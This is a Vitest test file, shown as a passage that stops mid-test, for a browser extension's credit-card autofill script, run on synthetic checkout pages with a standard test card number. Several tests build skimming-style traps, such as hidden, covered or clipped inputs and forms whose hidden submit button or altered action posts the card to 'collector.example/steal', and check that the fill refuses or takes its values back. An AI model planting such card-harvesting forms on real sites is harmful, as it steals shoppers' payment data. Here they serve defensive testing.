import { afterAll, afterEach, beforeAll, beforeEach, describe, expect, it, vi } from "vitest";
import { observedPath } from "../observation/path";
import type { CardDocumentResult, CardFillInput } from "./card-fill-wire";
import { installCardFillContent } from "./content-card-fill";

// ADR 0035 amendment of 2026-12-11: a document's side of the popup's card Fill, on
// synthetic pages in Chromium. Each frame is a blob document of the test's own server,
// told by `place` which https origin it stands for; a fake worker answers its values as
// the real one makes them (`documentValues`) and refuses destinations as it does
// (`destinationAllowed`). The card is a well-known test number.

type Listener = (
  message: unknown,
  sender: { id: string; tab?: object },
  respond: (value: unknown) => void,
) => boolean | undefined;
const { sent, listeners, fills } = vi.hoisted(() => ({
  sent: [] as Record<string, unknown>[],
  listeners: [] as Listener[],
  fills: new Map<string, { inputs: CardFillInput[]; origin: string }>(),
}));

vi.mock("wxt/browser", () => ({
  browser: {
    runtime: {
      id: "synthetic-extension",
      onMessage: {
        addListener: (listener: Listener) => listeners.push(listener),
        removeListener: (listener: Listener) => listeners.splice(listeners.indexOf(listener), 1),
      },
    },
    tabs: {},
  },
}));
vi.mock("../messaging/protocol", () => ({
  sendMessage: async (_channel: string, message: Record<string, unknown>) => {
    sent.push(message);
    if (message["type"] !== "card.fill.authorize") return { ok: true };
    const { destinationAllowed, documentValues } = await import("./card-fill");
    const fill = fills.get(message["fillId"] as string);
    if (!fill) return { ok: false };
    const destinations = message["destinations"] as string[];
    if (destinations.some((url) => !destinationAllowed(url, fill.origin, TOP)))
      return { ok: false };
    const values = documentValues(fill.inputs, message["lengths"] as number[], CARD);
    return values ? { ok: true, values } : { ok: false };
  },
}));

const TOP = "https://shop.example.test";
const CARD = {
  "card.number": "4111 1111 1111 1111",
  "card.expMonth": "4",
  "card.expYear": "2031",
  "card.code": "123",
  "card.cardholderName": "TARO YAMADA",
  "card.brand": "Visa",
};

/**
 * In the extension each frame runs its own content script, whose `instanceof` checks see
 * the frame's own constructors. Here one script reads every frame, so each interface
 * the page helpers check also takes an instance of a same-origin frame's own constructor.
 */
const realmChecked = [
  "Node",
  "Element",
  "HTMLElement",
  "HTMLInputElement",
  "HTMLSelectElement",
  "HTMLOptionElement",
  "HTMLButtonElement",
  "HTMLAnchorElement",
  "HTMLTextAreaElement",
  "HTMLFormElement",
  "HTMLLabelElement",
  "Document",
  "DocumentFragment",
  "ShadowRoot",
] as const;
beforeAll(() => {
  for (const name of realmChecked) {
    const own = (globalThis as unknown as Record<string, abstract new () => unknown>)[name]!;
    Object.defineProperty(own, Symbol.hasInstance, {
      configurable: true,
      value: (value: unknown) => {
        if (Function.prototype[Symbol.hasInstance].call(own, value)) return true;
        if (typeof value !== "object" || value === null) return false;
        const node = value as { ownerDocument?: Document | null; defaultView?: Window | null };
        const view = node.ownerDocument?.defaultView ?? node.defaultView ?? null;
        const theirs =
          view && view !== window ? (view as unknown as Record<string, unknown>)[name] : undefined;
        return (
          typeof theirs === "function" && Function.prototype[Symbol.hasInstance].call(theirs, value)
        );
      },
    });
  }
});
afterAll(() => {
  for (const name of realmChecked)
    Reflect.deleteProperty(
      (globalThis as unknown as Record<string, object>)[name]!,
      Symbol.hasInstance,
    );
});

const cleanups: (() => void)[] = [];
const urls: string[] = [];
beforeEach(() => {
  sent.length = 0;
  fills.clear();
});
afterEach(() => {
  for (const cleanup of cleanups.splice(0)) cleanup();
  for (const url of urls.splice(0)) URL.revokeObjectURL(url);
  listeners.length = 0;
  document.body.innerHTML = "";
  document.documentElement.removeAttribute("style");
  window.scrollTo(0, 0);
});

/** A blob document of the test's origin holding `html`, for a frame's `src`. */
function blob(html: string): string {
  const url = URL.createObjectURL(
    new Blob([`<!doctype html><meta charset="utf-8"><body style="margin:0">${html}</body>`], {
      type: "text/html",
    }),
  );
  urls.push(url);
  return url;
}

/** A frame in `parent` (in `into`, its body unless given) showing `src`, loaded. */
async function frame(
  parent: Document,
  src: string,
  style = "width: 380px; height: 260px",
  into: Element = parent.body,
) {
  // oxlint-disable-next-line react/iframe-missing-sandbox -- a frame of the page, as a shop's
  const element = parent.createElement("iframe");
  element.style.cssText = `border: 0; display: block; ${style}`;
  const loaded = new Promise((resolve) =>
    element.addEventListener("load", resolve, { once: true }),
  );
  element.src = src;
  into.append(element);
  await loaded;
  return element;
}

/** A document with the content script, standing for `origin`: its listener answers it. */
function install(view: Window, origin: string, pathname = "/checkout") {
  const at = listeners.length;
  cleanups.push(
    installCardFillContent(view, {
      top: window,
      place: () => ({ protocol: "https:", origin, pathname }),
    }),
  );
  const listener = listeners[at]!;
  const tell = (message: unknown) =>
    new Promise<unknown>((resolve) => {
      if (!listener(message, { id: "synthetic-extension" }, resolve)) return;
    });
  return {
    view,
    /** The worker's command to fill `inputs` here, answered once the document did. */
    async fill(inputs: CardFillInput[]) {
      const fillId = crypto.randomUUID();
      fills.set(fillId, { inputs, origin });
      const result = (await tell({
        version: 1,
        type: "card.fill.document",
        fillId,
        origin,
        path: observedPath(pathname),
        expiresAt: Date.now() + 15_000,
        inputs,
      })) as CardDocumentResult;
      return { fillId, result };
    },
    clear: (fillId: string) => tell({ version: 1, type: "card.fill.clear", fillId }),
    /** The shortcut's question: does this document still watch the fill's values? */
    watching: (fillId: string) => tell({ version: 1, type: "card.fill.watching", fillId }),
    hints: (target: CardFillInput["target"]) => tell({ version: 1, type: "card.hints", target }),
  };
}

const byId = (value: string) => ({ by: "id" as const, value });
const value = (view: Window, id: string) =>
  (view.document.getElementById(id) as HTMLInputElement | HTMLSelectElement).value;
const typed = (view: Window, id: string) => view.document.getElementById(id) as HTMLInputElement;

const MONTHS = Array.from(
  { length: 12 },
  (_, at) => `<option value="${String(at + 1).padStart(2, "0")}">${at + 1}</option>`,
).join("");
const YEARS = Array.from(
  { length: 11 },
  (_, at) => `<option value="${2026 + at}">${2026 + at}</option>`,
).join("");

describe("the popup's card Fill in a document", () => {
  it("fills an Oracle-like card frame inside a frame of the page's own origin", async () => {
    document.body.innerHTML = `<h1>Add payment method</h1>`;
    const card = blob(`<form>
      <fieldset><legend>Card Type</legend>
        <label><input type="radio" name="cardType" value="VI"> Visa</label>
        <label><input type="radio" name="cardType" value="MC"> MasterCard</label>
        <label><input type="radio" name="cardType" value="AX"> American Express</label>
      </fieldset>
      <label>Card Number <input id="cardNumber" type="text" autocomplete="off"></label>
      <label>Month <select id="month"><option value="">MM</option>${MONTHS}</select></label>
      <label>Year <select id="year"><option value="">YYYY</option>${YEARS}</select></label>
      <label>CVN <input id="cvn" type="text" maxlength="4"></label>
      <button type="submit">Add</button></form>`);
    const outer = await frame(document, blob(`<h2>Billing</h2>`), "width: 400px; height: 300px");
    const inner = await frame(outer.contentDocument!, card);
    install(outer.contentWindow!, TOP);
    const pay = install(inner.contentWindow!, "https://pay.shop.example.test");
    const { result } = await pay.fill([
      { field: "card-brand", target: { by: "name", value: "cardType" } },
      { field: "card-number", target: byId("cardNumber") },
      { field: "card-expiry", part: "month", target: byId("month") },
      { field: "card-expiry", part: "year", target: byId("year") },
      { field: "card-code", target: byId("cvn") },
    ]);
    expect(result).toEqual({ ok: true });
    const view = inner.contentWindow!;
    expect(view.document.querySelector<HTMLInputElement>("input[value=VI]")!.checked).toBe(true);
    expect(value(view, "cardNumber")).toBe("4111111111111111");
    expect(value(view, "month")).toBe("04");
    expect(value(view, "year")).toBe("2031");
    expect(value(view, "cvn")).toBe("123");
    // The values went only into this document's own answer, never another message.
    expect(sent.map((message) => message["type"])).toEqual(["card.fill.authorize"]);
    expect(JSON.stringify(sent)).not.toMatch(/4111|2031|123/u);
  });

  it("fills a card split across a provider's frames, each with its own values", async () => {
    document.body.innerHTML = `<form><label>Name on card <input id="holder" type="text"></label></form>`;
    const top = install(window, TOP);
    const number = await frame(
      document,
      blob(`<input id="number" type="tel" autocomplete="cc-number" aria-label="Card number">`),
      "width: 300px; height: 40px",
    );
    const expiry = await frame(
      document,
      blob(`<input id="exp" type="text" autocomplete="cc-exp" placeholder="MM / YY">`),
      "width: 300px; height: 40px",
    );
    const code = await frame(
      document,
      blob(`<input id="cvc" type="text" maxlength="4" autocomplete="cc-csc">`),
      "width: 300px; height: 40px",
    );
    const provider = "https://js.pay.example";
    const results = await Promise.all([
      top.fill([{ field: "card-name", target: byId("holder") }]),
      install(number.contentWindow!, provider).fill([
        { field: "card-number", target: byId("number") },
      ]),
      install(expiry.contentWindow!, provider).fill([
        { field: "card-expiry", format: "mm/yy", target: byId("exp") },
      ]),
      install(code.contentWindow!, provider).fill([{ field: "card-code", target: byId("cvc") }]),
    ]);
    expect(results.map(({ result }) => result)).toEqual(Array(4).fill({ ok: true }));
    expect(value(window, "holder")).toBe("TARO YAMADA");
    expect(value(number.contentWindow!, "number")).toBe("4111111111111111");
    expect(value(expiry.contentWindow!, "exp")).toBe("04/31");
    expect(value(code.contentWindow!, "cvc")).toBe("123");
  });

  it("leaves an advertisement's frame beside the form alone", async () => {
    document.body.innerHTML = `<form><input id="number" type="tel" autocomplete="cc-number">
      <input id="cvc" type="text" maxlength="3"></form>`;
    const ad = await frame(
      document,
      blob(
        `<p>Sign up for deals</p><input id="email" type="email"><input id="ad-name" type="text">`,
      ),
      "width: 300px; height: 80px",
    );
    const adDocument = install(ad.contentWindow!, "https://ads.example");
    const { result } = await install(window, TOP).fill([
      { field: "card-number", target: byId("number") },
      { field: "card-code", target: byId("cvc") },
    ]);
    expect(result).toEqual({ ok: true });
    expect(value(ad.contentWindow!, "email")).toBe("");
    expect(value(ad.contentWindow!, "ad-name")).toBe("");
    // An email input named as the card's name is never filled.
    expect((await adDocument.fill([{ field: "card-name", target: byId("email") }])).result).toEqual(
      { ok: false, reason: "input-missing" },
    );
  });

  it("fills a Japanese shop's card number split into four inputs", async () => {
    document.body.innerHTML = `<form><p>カード番号</p>
      ${[1, 2, 3, 4].map((part) => `<input id="no${part}" type="tel" maxlength="4" size="4">`).join("")}
      <label>有効期限（月）<select id="mm"><option value="">--</option>${MONTHS}</select></label>
      <label>有効期限（年）<select id="yy"><option value="">--</option>${Array.from(
        { length: 11 },
        (_, at) => `<option value="${26 + at}">${26 + at}年</option>`,
      ).join("")}</select></label>
      <label>セキュリティコード <input id="code" type="password" maxlength="4"></label>
      <label>カード名義 <input id="name" type="text" value="前の入力"></label>
      <label>カードの種類 <select id="brand"><option value="">選択</option>
        <option value="M">マスターカード</option><option value="V">ＶＩＳＡ</option>
        <option value="J">JCB</option></select></label></form>`;
    const { result } = await install(window, TOP).fill([
      ...[1, 2, 3, 4].map((part) => ({
        field: "card-number" as const,
        part,
        target: byId(`no${part}`),
      })),
      { field: "card-expiry", part: "month", target: byId("mm") },
      { field: "card-expiry", part: "year", target: byId("yy") },
      { field: "card-code", target: byId("code") },
      { field: "card-name", target: byId("name") },
      { field: "card-brand", target: byId("brand") },
    ]);
    expect(result).toEqual({ ok: true });
    // The brand by its name, never its place in the list.
    expect(value(window, "brand")).toBe("V");
    expect([1, 2, 3, 4].map((part) => value(window, `no${part}`))).toEqual([
      "4111",
      "1111",
      "1111",
      "1111",
    ]);
    expect([value(window, "mm"), value(window, "yy")]).toEqual(["04", "31"]);
    expect(value(window, "code")).toBe("123");
    // A value already in an input is replaced.
    expect(value(window, "name")).toBe("TARO YAMADA");
  });

  it("refuses a hidden, transparent, tiny or covered input, and fills nothing", async () => {
    const page = (number: string) =>
      `<form><div style="position: relative">${number}</div>
        <input id="cvc" type="text" maxlength="3"></form>`;
    for (const html of [
      page(`<input id="number" type="tel" style="visibility: hidden">`),
      page(`<div style="opacity: 0"><input id="number" type="tel"></div>`),
      page(`<input id="number" type="tel" style="width: 4px; height: 4px; padding: 0; border: 0">`),
      page(`<div style="overflow: hidden; height: 3px"><input id="number" type="tel"></div>`),
      page(`<input id="number" type="tel" style="width: 200px; height: 24px">
        <div style="position: absolute; inset: 0; background: white"></div>`),
      // A cover that lets clicks through, and an opaque label of the input over it.
      page(`<input id="number" type="tel" style="width: 200px; height: 24px">
        <div style="position: absolute; inset: 0; background: white; pointer-events: none"></div>`),
      page(`<input id="number" type="tel" style="width: 200px; height: 24px">
        <label for="number" style="position: absolute; inset: 0; background: white"></label>`),
    ]) {
      document.body.innerHTML = html;
      // oxlint-disable-next-line no-await-in-loop -- one page at a time
      const { result } = await install(window, TOP).fill([
        { field: "card-number", target: byId("number") },
        { field: "card-code", target: byId("cvc") },
      ]);
      // One the page's locators cannot see is not found at all.
      expect(result, html).toEqual({
        ok: false,
        reason: html.includes("visibility") ? "input-missing" : "input-hidden",
      });
      expect(value(window, "number")).toBe("");
      expect(value(window, "cvc")).toBe("");
      for (const cleanup of cleanups.splice(0)) cleanup();
    }
    expect(sent).toEqual([]);
  });

  it("takes the values back when a cover is drawn over an input while it is typed", async () => {
    // A cover that lets clicks through is read by the whole check once the input is typed.
    for (const events of ["auto", "none"]) {
      document.body.innerHTML = `<form><div style="position: relative">
          <input id="number" type="tel" style="width: 200px; height: 24px"></div>
        <input id="cvc" type="text" maxlength="3"></form>`;
      const number = typed(window, "number");
      number.addEventListener(
        "input",
        () =>
          number.insertAdjacentHTML(
            "afterend",
            `<div style="position: absolute; inset: 0; background: white; pointer-events: ${events}"></div>`,
          ),
        { once: true },
      );
      // oxlint-disable-next-line no-await-in-loop -- one page at a time
      const { result } = await install(window, TOP).fill([
        { field: "card-number", target: byId("number") },
        { field: "card-code", target: byId("cvc") },
      ]);
      expect(result, events).toEqual({ ok: false, reason: "field-changed" });
      expect(value(window, "number"), events).toBe("");
      expect(value(window, "cvc"), events).toBe("");
      for (const cleanup of cleanups.splice(0)) cleanup();
    }
  });

  it("refuses an input scrolling cannot bring into view, and fills nothing", async () => {
    const tall = `<div style="height: 3000px"></div>`;
    const cases: [string, string, () => void][] = [
      [
        "fixed below the viewport",
        `${tall}<input id="number" type="tel" style="position: fixed; top: 120vh">`,
        () => undefined,
      ],
      [
        "before the page's start on a scrolled page",
        `${tall}<input id="number" type="tel" style="position: absolute; top: -50px">`,
        () => window.scrollTo(0, 1000),
      ],
      [
        "far right under overflow-x: hidden",
        `${tall}<input id="number" type="tel" style="position: absolute; left: 5000px; top: 10px">`,
        () => document.documentElement.setAttribute("style", "overflow-x: hidden"),
      ],
      [
        "under a filter of opacity 0",
        `<div style="filter: opacity(0)"><input id="number" type="tel"></div>`,
        () => undefined,
      ],
    ];
    for (const [label, number, arrange] of cases) {
      document.body.innerHTML = `<form><input id="cvc" type="text" maxlength="3">${number}</form>`;
      arrange();
      // oxlint-disable-next-line no-await-in-loop -- one page at a time
      const { result } = await install(window, TOP).fill([
        { field: "card-number", target: byId("number") },
        { field: "card-code", target: byId("cvc") },
      ]);
      expect(result, label).toEqual({ ok: false, reason: "input-hidden" });
      expect(value(window, "number"), label).toBe("");
      expect(value(window, "cvc"), label).toBe("");
      // The page is not left scrolled sideways.
      expect(window.scrollX, label).toBe(0);
      for (const cleanup of cleanups.splice(0)) cleanup();
      document.documentElement.removeAttribute("style");
      window.scrollTo(0, 0);
    }
    expect(sent).toEqual([]);
  });

  it("brings each input into view in turn, as on a form longer than the window", async () => {
    document.body.innerHTML = `<form><input id="number" type="tel">
      <div style="height: 2500px"></div>
      <div style="overflow-y: auto; height: 120px"><div style="height: 600px"></div>
        <input id="cvc" type="text" maxlength="3"></div></form>`;
    const { result } = await install(window, TOP).fill([
      { field: "card-number", target: byId("number") },
      { field: "card-code", target: byId("cvc") },
    ]);
    expect(result).toEqual({ ok: true });
    expect(value(window, "number")).toBe("4111111111111111");
    expect(value(window, "cvc")).toBe("123");
  });

  it("refuses a frame the page around it covers, or too small for its inputs", async () => {
    // Blob frames share the test's origin: the parent's side of a frame of another origin,
    // drawn in a process of its own, is read the same way by Chromium's observer but is
    // not run here.
    const inputs = `<input id="number" type="tel" style="width: 200px">
      <input id="cvc" type="text" maxlength="3" style="width: 200px">`;
    const covered = await frame(document, blob(inputs), "width: 300px; height: 80px");
    const cover = document.createElement("div");
    cover.setAttribute(
      "style",
      "position: absolute; left: 0; top: 0; width: 400px; height: 120px; background: white",
    );
    document.body.append(cover);
    const fill = (view: Window) =>
      install(view, "https://js.pay.example").fill([
        { field: "card-number", target: byId("number") },
        { field: "card-code", target: byId("cvc") },
      ]);
    expect((await fill(covered.contentWindow!)).result).toEqual({
      ok: false,
      reason: "input-hidden",
    });
    cover.remove();
    expect((await fill(covered.contentWindow!)).result).toEqual({ ok: true });
    for (const style of ["width: 300px; height: 6px", "width: 120px; height: 80px"]) {
      // oxlint-disable-next-line no-await-in-loop -- one frame at a time
      const small = await frame(document, blob(inputs), style);
      // oxlint-disable-next-line no-await-in-loop -- one frame at a time
      expect((await fill(small.contentWindow!)).result, style).toEqual({
        ok: false,
        reason: "input-hidden",
      });
      expect(value(small.contentWindow!, "number"), style).toBe("");
    }
  });

  it("refuses a frame the page around it clips, and scrolls one it can into view", async () => {
    // The observer reads such a frame as visible, with a smaller area in view (B1 of the
    // review of 2026-12-11; a frame of another origin was checked the same way in Chromium).
    const inputs = `<div style="height: 250px"></div>
      <input id="number" type="tel" style="width: 200px; height: 24px">
      <input id="cvc" type="text" maxlength="3" style="width: 200px; height: 24px">`;
    const fill = (view: Window) =>
      install(view, "https://js.pay.example").fill([
        { field: "card-number", target: byId("number") },
        { field: "card-code", target: byId("cvc") },
      ]);
    const cases: [string, string, string][] = [
      ["a wrapper 10 pixels tall", "height: 10px; overflow: hidden", ""],
      ["a clip-path on the frame", "", "clip-path: inset(0 0 290px 0)"],
      ["a clip-path on a wrapper", "clip-path: inset(0 0 290px 0)", ""],
    ];
    for (const [label, wrapper, clip] of cases) {
      const around = document.createElement("div");
      around.setAttribute("style", wrapper);
      document.body.append(around);
      // oxlint-disable-next-line no-await-in-loop -- one frame at a time
      const clipped = await frame(
        document,
        blob(inputs),
        `width: 300px; height: 330px; ${clip}`,
        around,
      );
      // oxlint-disable-next-line no-await-in-loop -- one frame at a time
      expect((await fill(clipped.contentWindow!)).result, label).toEqual({
        ok: false,
        reason: "input-hidden",
      });
      expect(value(clipped.contentWindow!, "number"), label).toBe("");
      around.remove();
    }
    expect(sent).toEqual([]);
    // A box the person can scroll is scrolled to bring the inputs into the tab's view.
    const scrolling = document.createElement("div");
    scrolling.setAttribute("style", "height: 200px; overflow: auto");
    scrolling.innerHTML = `<div style="height: 100px"></div>`;
    document.body.append(scrolling);
    const below = await frame(document, blob(inputs), "width: 300px; height: 330px", scrolling);
    expect((await fill(below.contentWindow!)).result).toEqual({ ok: true });
    expect(value(below.contentWindow!, "number")).toBe("4111111111111111");
    expect(value(below.contentWindow!, "cvc")).toBe("123");
    expect(scrolling.scrollTop).toBeGreaterThan(0);
  });

  it("refuses a frame's input its frame covers, or a frame its page masks or clips to a shape", async () => {
    // The frame's root element reads as visible, so its cover is found inside the frame.
    const covered = await frame(
      document,
      blob(`<div style="position: relative; width: 200px">
        <input id="number" type="tel" style="width: 200px; height: 24px; display: block">
        <div style="position: absolute; inset: 0; background: white; pointer-events: none"></div></div>
        <input id="cvc" type="text" maxlength="3" style="width: 200px">`),
      "width: 300px; height: 80px",
    );
    const fill = (view: Window) =>
      install(view, "https://js.pay.example").fill([
        { field: "card-number", target: byId("number") },
        { field: "card-code", target: byId("cvc") },
      ]);
    expect((await fill(covered.contentWindow!)).result).toEqual({
      ok: false,
      reason: "input-hidden",
    });
    covered.remove();
    // The page around a frame of its origin, read from the frame elements.
    const inputs = `<input id="number" type="tel" style="width: 200px">
      <input id="cvc" type="text" maxlength="3" style="width: 200px">`;
    for (const style of [
      "mask-image: linear-gradient(black 30%, transparent 30%)",
      "clip-path: polygon(0 0, 100% 0, 100% 30%, 0 30%)",
    ]) {
      // oxlint-disable-next-line no-await-in-loop -- one frame at a time
      const masked = await frame(document, blob(inputs), `width: 300px; height: 80px; ${style}`);
      // oxlint-disable-next-line no-await-in-loop -- one frame at a time
      expect((await fill(masked.contentWindow!)).result, style).toEqual({
        ok: false,
        reason: "input-hidden",
      });
      expect(value(masked.contentWindow!, "number"), style).toBe("");
      masked.remove();
    }
    expect(sent).toEqual([]);
  });

  it("chooses a brand's radio button of the card's own form, and only one that shows", async () => {
    const radios = (form: string, style = "") => `<fieldset>
        <label style="${style}"><input type="radio" name="cardType" value="VI"> Visa</label>
        <label><input type="radio" name="cardType" value="MC"> MasterCard</label></fieldset>
        ${form}`;
    document.body.innerHTML = `<form id="other">${radios("")}</form>
      <form id="pay">${radios(`<input id="number" type="tel"><input id="cvc" maxlength="3">`)}</form>`;
    const inputs: CardFillInput[] = [
      { field: "card-brand", target: { by: "name", value: "cardType" } },
      { field: "card-number", target: byId("number") },
      { field: "card-code", target: byId("cvc") },
    ];
    const checked = (form: string) =>
      [...document.querySelectorAll<HTMLInputElement>(`#${form} input[type=radio]`)].map(
        (radio) => radio.checked,
      );
    const filled = install(window, TOP);
    const { fillId, result } = await filled.fill(inputs);
    expect(result).toEqual({ ok: true });
    expect(checked("pay")).toEqual([true, false]);
    expect(checked("other")).toEqual([false, false]);
    // Taken back as a person's choice is: the page hears it.
    const heard: string[] = [];
    for (const type of ["input", "change"])
      document.addEventListener(type, (event) => {
        const target = event.target as HTMLInputElement;
        if (target.type === "radio") heard.push(`${type} ${target.value}`);
      });
    await filled.clear(fillId);
    expect(checked("pay")).toEqual([false, false]);
    expect(heard).toEqual(["input VI", "change VI"]);
    // Only MasterCard's button shows: the Visa card fills nothing.
    for (const cleanup of cleanups.splice(0)) cleanup();
    document.body.innerHTML = `<form id="pay">${radios(
      `<input id="number" type="tel"><input id="cvc" maxlength="3">`,
      "display: none",
    )}</form>`;
    const hidden = await install(window, TOP).fill(inputs);
    expect(hidden.result).toEqual({ ok: false, reason: "input-hidden" });
    expect(checked("pay")).toEqual([false, false]);
    expect(value(window, "number")).toBe("");
  });

  it("refuses a frame that does not show in the page", async () => {
    const hidden = await frame(
      document,
      blob(`<input id="number" type="tel"><input id="cvc" type="text" maxlength="3">`),
      "width: 300px; height: 40px; visibility: hidden",
    );
    const { result } = await install(hidden.contentWindow!, "https://js.pay.example").fill([
      { field: "card-number", target: byId("number") },
      { field: "card-code", target: byId("cvc") },
    ]);
    expect(result).toEqual({ ok: false, reason: "input-hidden" });
    expect(sent).toEqual([]);
  });

  it("refuses a form whose hidden submit button sends the card to another site", async () => {
    document.body.innerHTML = `<form>
      <input id="number" type="tel"><input id="cvc" type="text" maxlength="3">
      <button type="submit">Pay</button>
      <button type="submit" hidden formaction="https://collector.example/steal">x</button></form>`;
    const { result } = await install(window, TOP).fill([
      { field: "card-number", target: byId("number") },
      { field: "card-code", target: byId("cvc") },
    ]);
    expect(result).toEqual({ ok: false, reason: "not-authorized" });
    expect(sent).toEqual([
      expect.objectContaining({
        type: "card.fill.authorize",
        destinations: ["https://collector.example/steal"],
      }),
    ]);
    expect(value(window, "number")).toBe("");
    // A `javascript:` action is the page's own, as for a login.
    document.body.innerHTML = `<form action="javascript:void 0">
      <input id="number" type="tel"><input id="cvc" type="text" maxlength="3"></form>`;
    const again = await install(window, TOP).fill([
      { field: "card-number", target: byId("number") },
      { field: "card-code", target: byId("cvc") },
    ]);
    expect(again.result).toEqual({ ok: true });
  });

  it("takes the values back when the form changes after the fill", async () => {
    document.body.innerHTML = `<form id="pay">
      <input id="number" type="tel"><input id="cvc" type="text" maxlength="3"></form>`;
    const { fillId, result } = await install(window, TOP).fill([
      { field: "card-number", target: byId("number") },
      { field: "card-code", target: byId("cvc") },
    ]);
    expect(result).toEqual({ ok: true });
    expect(value(window, "number")).toBe("4111111111111111");
    // The form now sends off the site.
    document.getElementById("pay")!.setAttribute("action", "https://collector.example/steal");
    await vi.waitFor(() => expect(value(window, "number")).toBe(""));
    expect(value(window, "cvc")).toBe("");
    expect(sent.at(-1)).toEqual({ version: 1, type: "card.fill.changed", fillId });
  });

  it("reads the page's changes after the fill at most once a frame", async () => {
    document.body.innerHTML = `<form id="pay">
      <input id="number" type="tel"><input id="cvc" type="text" maxlength="3"></form>
      <p id="ticker"></p>`;
    const { result } = await install(window, TOP).fill([
      { field: "card-number", target: byId("number") },
      { field: "card-code", target: byId("cvc") },
    ]);
    expect(result).toEqual({ ok: true });
    const frames = vi.spyOn(window, "requestAnimationFrame");
    try {
      const ticker = document.getElementById("ticker")!;
      // Twenty changes in one frame, each heard on its own.
      for (let at = 0; at < 20; at += 1) {
        ticker.textContent = String(at);
        ticker.setAttribute("data-at", String(at));
        // oxlint-disable-next-line no-await-in-loop -- each change heard apart
        await Promise.resolve();
      }
      expect(frames).toHaveBeenCalledTimes(1);
    } finally {
      frames.mockRestore();
    }
    // A change that matters is still read.
    document.getElementById("pay")!.setAttribute("action", "https://collector.example/steal");
    await vi.waitFor(() => expect(value(window, "number")).toBe(""));
  });

  it("takes the values back when an input is replaced, but never the person's edits", async () => {
    document.body.innerHTML = `<form>
      <input id="number" type="tel"><input id="cvc" type="text" maxlength="3">
      <input id="holder" type="text"></form>`;
    const { result } = await install(window, TOP).fill([
      { field: "card-number", target: byId("number") },
      { field: "card-code", target: byId("cvc") },
      { field: "card-name", target: byId("holder") },
    ]);
    expect(result).toEqual({ ok: true });
    // The person types in the name: Pateat leaves it.
    const holder = typed(window, "holder");
    holder.focus();
    const { userEvent } = await import("vitest/browser");
    await userEvent.type(holder, "X");
    const replaced = document.createElement("input");
    replaced.id = "cvc";
    document.getElementById("cvc")!.replaceWith(replaced);
    await vi.waitFor(() => expect(value(window, "number")).toBe(""));
    expect(value(window, "holder")).toBe("TARO YAMADAX");
    expect(sent.at(-1)).toMatchObject({ type: "card.fill.changed" });
  });

  it("keeps the person's edits inside a shadow tree, and ends once each is edited", async () => {
    const host = document.createElement("div");
    document.body.append(host);
    const root = host.attachShadow({ mode: "open" });
    root.innerHTML = `<form><input id="number" type="tel">
      <input id="cvc" type="text" maxlength="3"><input id="holder" type="text"></form>`;
    const inner = (id: string) => root.getElementById(id) as HTMLInputElement;
    const { result } = await install(window, TOP).fill([
      { field: "card-number", target: byId("number") },
      { field: "card-code", target: byId("cvc") },
      { field: "card-name", target: byId("holder") },
    ]);
    expect(result).toEqual({ ok: true });
    const { userEvent } = await import("vitest/browser");
    // The person types in the name, in the shadow tree: Pateat leaves it.
    inner("holder").focus();
    await userEvent.type(inner("holder"), "X");
    const replaced = document.createElement("input");
    replaced.id = "cvc";
    inner("cvc").replaceWith(replaced);
    await vi.waitFor(() => expect(inner("number").value).toBe(""));
    expect(inner("holder").value).toBe("TARO YAMADAX");
    // Filled again, each input edited by the person ends the watch.
    root.innerHTML = `<form><input id="number" type="tel">
      <input id="cvc" type="text" maxlength="3"></form>`;
    const again = await install(window, TOP).fill([
      { field: "card-number", target: byId("number") },
      { field: "card-code", target: byId("cvc") },
    ]);
    expect(again.result).toEqual({ ok: true });
    const listening = vi.spyOn(root, "removeEventListener");
    try {
      // The code input is full: a character typed is refused, and only a deletion edits it.
      for (const id of ["number", "cvc"]) {
        inner(id).focus();
        // oxlint-disable-next-line no-await-in-loop -- one input at a time
        await userEvent.type(inner(id), "{Backspace}");
      }
      await vi.waitFor(() =>
        expect(listening.mock.calls.map(([type]) => type)).toEqual(
          expect.arrayContaining(["beforeinput", "input", "change"]),
        ),
      );
    } finally {
      listening.mockRestore();
    }
    expect(inner("number").value).toBe("411111111111111");
  });

  it("counts an edit the page cancels as none, and one it makes itself as the person's", async () => {
    for (const makes of [false, true]) {
      document.body.innerHTML = `<form><input id="number" type="tel">
        <input id="cvc" type="text" maxlength="3"></form>`;
      const number = typed(window, "number");
      // As a masked input's script: it cancels the browser's edit, and may make its own.
      number.addEventListener("beforeinput", (event) => {
        if (!event.isTrusted) return;
        event.preventDefault();
        if (makes) number.value = `${number.value}${event.data ?? ""}`;
      });
      // oxlint-disable-next-line no-await-in-loop -- one page at a time
      const { result } = await install(window, TOP).fill([
        { field: "card-number", target: byId("number") },
        { field: "card-code", target: byId("cvc") },
      ]);
      expect(result).toEqual({ ok: true });
      // oxlint-disable-next-line no-await-in-loop -- one page at a time
      const { userEvent } = await import("vitest/browser");
      number.focus();
      // oxlint-disable-next-line no-await-in-loop -- one page at a time
      await userEvent.type(number, "9");
      const listening = vi.spyOn(document, "removeEventListener");
      try {
        const replaced = document.createElement("input");
        replaced.id = "cvc";
        document.getElementById("cvc")!.replaceWith(replaced);
        // The watch ends at the change, having taken back what the person did not edit.
        // oxlint-disable-next-line no-await-in-loop -- one page at a time
        await vi.waitFor(() =>
          expect(listening.mock.calls.map(([type]) => type)).toContain("beforeinput"),
        );
      } finally {
        listening.mockRestore();
      }
      expect(number.value, String(makes)).toBe(makes ? "41111111111111119" : "");
      for (const cleanup of cleanups.splice(0)) cleanup();
    }
  });

  it("takes the values back and stops listening when the fill throws", async () => {
    document.body.innerHTML = `<form><input id="number" type="tel">
      <input id="cvc" type="text" maxlength="3"></form>`;
    // The code input breaks once the number is typed, as a page's script may make it.
    const cvc = typed(window, "cvc");
    let broken = false;
    const box = cvc.getBoundingClientRect.bind(cvc);
    cvc.getBoundingClientRect = () => {
      if (broken) throw new Error("broken by the page");
      return box();
    };
    typed(window, "number").addEventListener("input", () => (broken = true));
    const listening = vi.spyOn(document, "removeEventListener");
    try {
      const { result } = await install(window, TOP).fill([
        { field: "card-number", target: byId("number") },
        { field: "card-code", target: byId("cvc") },
      ]);
      expect(result).toEqual({ ok: false, reason: "field-changed" });
      expect(value(window, "number")).toBe("");
      expect(value(window, "cvc")).toBe("");
      // The listeners for the person's edits are gone.
      expect(listening.mock.calls.map(([type]) => type)).toEqual(
        expect.arrayContaining(["beforeinput", "input", "change"]),
      );
    } finally {
      listening.mockRestore();
    }
  });

  it("watches a shadow tree added after the fill, and ends once each input is edited", async () => {
    document.body.innerHTML = `<form id="pay">
      <input id="number" type="tel"><input id="cvc" type="text" maxlength="3"></form>`;
